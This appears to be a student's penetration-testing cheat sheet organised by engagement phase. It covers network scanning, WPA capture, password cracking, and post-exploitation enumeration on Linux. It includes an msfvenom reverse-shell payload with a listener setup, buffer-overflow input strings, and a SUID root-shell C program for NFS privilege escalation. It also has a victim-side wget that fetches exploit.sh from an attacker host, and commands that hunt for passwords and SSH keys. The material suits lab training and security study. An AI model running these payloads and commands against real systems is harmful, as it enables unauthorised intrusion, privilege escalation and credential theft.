# Red Team vs. Blue Team Comprehensive Toolset

This document provides a deep analysis and reference guide for some tools included in the exercise materials. It covers the full lifecycle of an engagement: Fingerprinting, Enumeration, Exploitation, and Post-Exploitation.

It will be updated in the future, as this is a reference work that will be completed before graduation week.

## Phase 1: Network Reconnaissance and Fingerprinting

### ICMP and Connectivity Tools

**ping**
The standard tool for testing connectivity using ICMP Echo Requests. It verifies if a specific host is online and reachable.
```bash
# Continuous ping to a target
ping 192.168.1.1

# Send exactly 10 packets
ping -c 10 192.168.1.1

# Specify packet size (e.g., 32 bytes)
ping -s 32 192.168.1.1

# Scan a subnet range (generates target list from mask)
fping -g 192.168.1.0/24

# Scan and show only targets that are alive
fping -a -g 192.168.1.0/24

# Linux/macOS: Trace the path to a domain
traceroute example.com

# Windows: Trace path without resolving DNS names (faster)
tracert -d example.com

# Scan the local network interface for active hosts
arp-scan --localnet

# Host Discovery (Ping Sweep)
# Identifies live hosts without scanning ports.
nmap -sn 192.168.1.0/24

# TCP SYN Scan (Stealth Scan)
# Performs a half-open scan. It sends a SYN packet; if a SYN/ACK is received, the port is open. It creates less log noise than a full connect scan. Requires root privileges.
nmap -sS 192.168.1.10

# UDP Scan
# Scans for open UDP ports (DNS, SNMP, DHCP). This is generally slower than TCP scanning.
nmap -sU 192.168.1.10

# Version Detection
# Interrogates open ports to determine the service name and version number running.
nmap -sV 192.168.1.10

# Full Port Scan
# Scans all 65,535 ports instead of just the top 1000.
nmap -p- 192.168.1.10

# Script Scan
# Runs the default set of Nmap Scripting Engine (NSE) scripts for advanced discovery and vulnerability detection.
nmap -sC 192.168.1.10

# Query Mail Exchange (MX) records
dig example.com MX

# Attempt a Zone Transfer (AXFR)
# Tries to request a copy of the entire DNS zone file. Only works on misconfigured nameservers.
dig @ns1.example.com example.com AXFR

# Query for Name Server (NS) records
nslookup -type=NS example.com

# Resolve a domain name to an IP address
host example.com

# Brute force subdomains using a file
dnsenum example.com -f subdomains.txt

# Enable monitor mode on the wireless interface
airmon-ng start wlan0

# Monitor all networks to find targets
airodump-ng wlan0mon

# Capture packets from a specific target
# --bssid: The MAC address of the Access Point
# --channel: The channel the AP is on
# --write: Output filename prefix
airodump-ng --bssid 00:11:22:33:44:55 --channel 6 --write capture_file wlan0mon

# Automatically scan for and attack WPA networks
wifite --wpa

# Run the OpenVAS container in detached mode mapping port 443
sudo docker run -d -p 443:443 --name openvas mikesplain/openvas
``` 

## Phase 2: Password Attacks and Enumeration
```bash
# cewl Custom Word List generator. It scrapes a target website to gather words, creating a dictionary specific to the target organization's terminology.
# Crawl target.com to a depth of 5, minimum word length 5, output to list.txt
cewl -w list.txt -d 5 -m 5 [http://target.com](http://target.com)

# Generate 6-character passwords starting with "pass" followed by 2 numbers
# % represents a number
crunch 6 6 -t pass%% -o wordlist.txt

# Run in interactive mode
python3 cupp.py -i

# Run in interactive mode
python3 cupp.py -i

# Sort a list and remove duplicate lines
sort combined_list.txt | uniq -u > cleaned_list.txt

# Password cracking

# hashid Identifies the type of hash used (e.g., identifying if a string is MD5, SHA-256, or NTLM) to select the correct cracking mode.
# Identify the hash type of a string
hashid <hash_string>

# Dictionary Attack (Mode 0 = MD5)
hashcat -a 0 -m 0 <hash_file> wordlist.txt

# Brute-Force Attack
# -a 3: Brute-force mode
# ?d?d?d?d: Mask for exactly 4 digits
hashcat -a 3 ?d?d?d?d --stdout

# Rule-based attack using the "best64" mutation rules
john --wordlist=list.txt --rules=best64 --stdout

# Extract hash from a ZIP file
zip2john file.zip > hash.txt

# Extract hash from a RAR file
rar2john file.rar > hash.txt

# Extract hash from an SSH private key (id_rsa)
ssh2john id_rsa > hash.txt
```

## Phase 3: System Enumeration (Post-Exploitation)
System Information Commands Standard Linux commands used to manually profile a compromised system.
```bash
# Show hostname
hostname

# Show kernel and system architecture
uname -a

# Show OS release info
cat /etc/issue

# Show running processes (detailed)
ps aux

# Show current user ID and group
id

# Review command history
history

# Show environment variables
env

# List all user accounts
cat /etc/passwd | cut -d ":" -f 1
```

## Phase 4: Exploitation and Binary Analysis
```bash
# Metasploit Framework

# msfvenom A command-line instance of Metasploit that is used to generate and encode payloads (shellcode).
# Generate a Linux Reverse TCP Shell (ELF binary)
# LHOST: Attacker's IP
# LPORT: Port to listen on
msfvenom -p linux/x64/shell/reverse_tcp LHOST=<IP> LPORT=<PORT> -f elf > payload

# Start Metasploit without the banner (quiet mode)
msfconsole -q

# Commands inside msfconsole to start a listener:
# use exploit/multi/handler
# set PAYLOAD linux/x64/shell/reverse_tcp
# set LHOST <IP>
# set LPORT <PORT>
# run

# Binary Analysis & Debugging

# These tools are used for analyzing binaries and developing buffer overflow exploits.

# gdb The GNU Debugger. It allows you to see what is going on inside another program while it executes.

# Start GDB quietly with a specific binary
gdb -q ./vulnerable_binary

# (Inside GDB) Set a breakpoint at the main function
break main

# (Inside GDB) Run the program with a specific input
run $(python3 -c 'print("A"*100)')

# objdump Displays information about object files. It is primarily used to disassemble binaries to view assembly instructions.
# Disassemble a binary using Intel syntax
objdump -M intel -D binary_file

# ldd Prints the shared objects (libraries) required by each program or shared object specified on the command line.
# View library dependencies
ldd ./binary_file

# hexdump A filter that displays the specified files in a user-specified format (hexadecimal, decimal, octal, ASCII).
# Verify the hex structure of a generated payload
python3 -c 'print("A"*100)' | hexdump -C

# msfelfscan A utility to search for specific instruction sequences (opcodes) within an ELF binary. Useful for finding "jmp esp" addresses.
# Search for 'jmp esp' instructions in a binary
/usr/share/framework2/msfelfscan -f ./binary -j esp

# Payload Scripting

# Used to generate raw byte streams for buffer overflow inputs.
# perl Used to print non-printable characters and repeat strings for stack smashing.
# Print 500 'A's followed by a specific memory address in little-endian format
perl -e 'print "A"x500 . "\x39\x93\x04\x08"'

# python3 Alternative to Perl for generating exploit strings.
# Print byte sequence
python3 -c 'import sys; sys.stdout.buffer.write(b"\xc0")'

# Privilege Escalation Exploits

# export (PATH Manipulation) If a SUID binary runs a command without a full path, attackers can modify the PATH variable to force the binary to run a malicious script instead of the intended system command.
# Add the current directory or /tmp to the beginning of the PATH
export PATH=/tmp:$PATH

# gcc The GNU C Compiler. Used to compile exploit code (usually C) natively on the target machine.
# Compile a C source file into an executable named 'exploit'
gcc -o exploit exploit.c

# mount (NFS) If a target exposes an NFS share with no_root_squash, an attacker can mount it, write a SUID binary as root, and execute it on the target to gain privileges.
# Mount a remote NFS share to a local directory
mount -o rw <target_ip>:/remote/path /local/mount/point


# Privilege escalation exploit
int main() {
    setgid(0);
    setuid(0);
    system("/bin/sh");
    return 0;
}

# compiling instructions + SUID allowance
# In the mounted folder
gcc exploit.c -o exploit -w

chmod +s exploit
```

## Useful linux commands
Basic System Information

    Hostname: 

```bash 
hostname
```

    System Info: 
```bash 
uname -a
```
    OS Release: 
```bash 
cat /etc/issue
```
    Env Variables: 
```bash 
env
```
Process Enumeration

    All Processes: 
```bash 
    ps -A
```
    Process Tree: 
```bash 
    ps axjf
```
    Detailed Processes: 
```bash 
    ps aux
```
Network Enumeration

    Interfaces: 
```bash 
    ifconfig 
    ip addr
```
    Routing Table: 
```bash 
    ip route
```
    Listening Ports: 
```bash 
    netstat -l
```
    All TCP Ports: 
```bash 
    netstat -at
```
    All UDP Ports: 
```bash 
    netstat -au
```
    Statistics: 
```bash 
    netstat -s
```
    Service Info: 
```bash 
    netstat -tp
```
    Listening w/ PIDs: 
```bash 
    netstat -tulpn
```
    Socket Stats: 
```bash 
    ss -tulpn
```
    ARP Cache: 
```bash 
    arp -a
```
User & Group Enumeration

    Current User: 
```bash 
    id
```
    Specific User: 
```bash 
    id <user>
```
    Logged in Users: 
```bash 
    w or last
```
    All Users: 
```bash 
    cat /etc/passwd
```
    All Groups: 
```bash 
    cat /etc/group
```
    Command History: 
```bash 
    history 
    cat /home/<user>/.bash_history
```
Privilege Escalation Hunting

    Sudo Permissions: 
```bash 
    sudo -l
```
    SUID Files: 
```bash 
    find / -perm -u=s -type f 2>/dev/null
```
    SGID Files: 
```bash 
    find / -perm -g=s -type f 2>/dev/null
```
    Capabilities: 
```bash 
    getcap -r / 2>/dev/null
```
    Writable Dirs: 
```bash 
    find / -writable -type d 2>/dev/null | cut -d "/" -f 2,3 | grep -v proc | sort -u
```
    Cron Jobs: 
```bash 
    cat /etc/crontab
```
    NFS Exports: 
```bash 
    cat /etc/exports
```
    Remote NFS: 
```bash 
    showmount -e <VICTIM_IP>
```
Sensitive File Hunting

    Search "password": 
```bash 
    grep -iR "password" /var/www/ 2>/dev/null
```
    Find SSH Keys: 
```bash 
    find / -name id_rsa 2>/dev/null
```
File Transfer & Shell Stabilization

    Python Server (Attacker): 
```bash 
    python3 -m http.server 80
```
    Download (Victim): 
```bash 
    wget http://<ATTACKER_IP>/exploit.sh
```
    Stabilize Shell: 
```bash 
python3 -c 'import pty; pty.spawn("/bin/bash")'
```